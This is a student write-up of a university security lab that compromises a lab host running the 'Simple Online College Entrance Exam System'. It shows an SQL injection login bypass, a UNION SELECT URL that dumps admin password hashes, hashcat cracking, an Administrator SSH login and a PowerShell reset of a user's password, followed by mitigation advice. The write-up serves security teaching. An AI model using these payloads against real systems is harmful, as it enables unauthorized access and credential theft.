## Exploiting Gloin Lab

### Reconnaissance 
First, I used the [dns-resolver](https://github.com/seabar24/SEC-335/blob/Home/dns-resolver.sh) script from one of our previous labs to run a dns resolution for our target `gloin.shire.org`.

I find that the IP Address for our target is `10.0.5.31` and being an `nmap` scan against it. This reveals some target ports/services to scan for more info.

![image](https://github.com/seabar24/SEC-335/assets/71162295/857779fc-2331-4d0f-976b-ee8354a5d20c)

Running a full scan using the command `sudo nmap 10.0.5.31 -p 22,443,3389 -A` reveals more about each service and the OS being used for the target which appears to be Windows.

![image](https://github.com/seabar24/SEC-335/assets/71162295/4cd64387-8c40-471d-be89-7ea2b1955ee3)

If we traverse to the source, we can see that it's running a web service known as `Simple Online College Entrance Exam System`. 

![image](https://github.com/seabar24/SEC-335/assets/71162295/c26ae620-71cb-4307-b3f3-dc45c1ccc0c1)

### SQL Injection Testing

Testing in Reference Code field by putting in an `1'` will show an `error occured`. This means that the service is vulnerable to SQL Injections and may be exploited to further Injections.

![image](https://github.com/seabar24/SEC-335/assets/71162295/6bc8e65a-5490-49dd-adf1-d3a29e1e6abf)

Provided with a hint by the professor, I did some investigating into the `Simple Online College Entrance Exam System` and was able to discover an admin login page.

![image](https://github.com/seabar24/SEC-335/assets/71162295/6fcbad17-2408-466b-90ed-a2a4ea9d2b7b)

Using a simple SQL Injection command, we can successfully login as the Administrator account to the Exam Site

```
1' OR 1=1 --
```

Password must have something within it's field to successfully login!

![image](https://github.com/seabar24/SEC-335/assets/71162295/824ae124-3bdb-475c-ac26-cf1385a537b4)

Using another hint from the professor, there is an exploit with `Simple Online College Entrance Exam System` with [Multiple SQL Injection](https://www.exploit-db.com/exploits/50398)

Running the following command within the SQL Injection will give out the admin's password hash from the `admin_list` with the SQL Database:
```
https://10.0.5.31/entrance_exam/take_exam.php?id=%27+UNION+SELECT+1,username||%27;%27||password,3,4,5,6,7+FROM+admin_list
```

![image](https://github.com/seabar24/SEC-335/assets/71162295/f2d340bd-c7aa-4fbd-9eca-640dc5e6fc51)

### Password Cracking

Using the tool [hash-identifier](https://www.kali.org/tools/hash-identifier/), we can copy and paste the hash and see that it is most likely using MD4/5 as it's hashing algorithm.
```
hash-identifier 4214db3884e9cd913b49d5b44e49ae96
```

![image](https://github.com/seabar24/SEC-335/assets/71162295/f71d20e0-edce-485b-a18c-ec8549aef3ce)

Then using `hashcat` we can run a password crack against the hash using the `MD5` method to receive the `Administrator` password:
```
hashcat -m 0 4214db3884e9cd913b49d5b44e49ae96 /path/to/wordlist -o outputfile
```

![image](https://github.com/seabar24/SEC-335/assets/71162295/f03cfb97-b019-4deb-b0b2-a0e20a73d040)

Using `cat` on the output file we can see the password found from the hash:

![image](https://github.com/seabar24/SEC-335/assets/71162295/a869dc08-8618-4787-95de-62cae544a923)

Now we can ssh using the `Administrator@10.0.5.31` as our login and the password from hashcat to gain access to the Administrator account from our host:

```
ssh Administrator@10.0.5.31
```

![image](https://github.com/seabar24/SEC-335/assets/71162295/911eed78-69be-4e75-9600-aa9c823729ea)

### Accessing Gloin

Traversing to the `C:\Users` directory reveals that there is a user called `gloin`. As an Administrator, we can use the following Powershell Commands to change the password of `gloin` and then be able to gain access to the `gloin` user.

```
$password=ConvertTo-SecureString '<newpassword>' -AsPlainText -Force
Set-LocalUser -Name gloin -Password $password -Verbose
```

Now we should be able to sign in using ssh to `gloin@10.0.5.31`

![image](https://github.com/seabar24/SEC-335/assets/71162295/f3534eb8-bfce-445a-87a4-f49a616bacd8)

![image](https://github.com/seabar24/SEC-335/assets/71162295/7f6057ca-f745-44bc-a73c-771db1982e6f)

## Vulnerability Mitigation

Some suggestions for a System Administrator to consider would be prepared statements and not reusing passwords. Prepare Statements are as they sound, they are prepared statements within the database that will prepare the SQL code and store the results before executing it, separating it from the data. This helps prevent against SQL Injections immensely. Another benefit would be to not use the same Administrative Password between different services to make it more difficult for hackers to attempt to gain access from service to actual server. 

## Trouble in the Lab

The main trouble I had during the lab was trying to get the correct SQL Commands and looking into the admin_list for doing the admin_list SQL Injection. Other than that, it wasn't too bad. I had some errors with hashcat not showing the password, but it eventually worked by making be put into an output file. 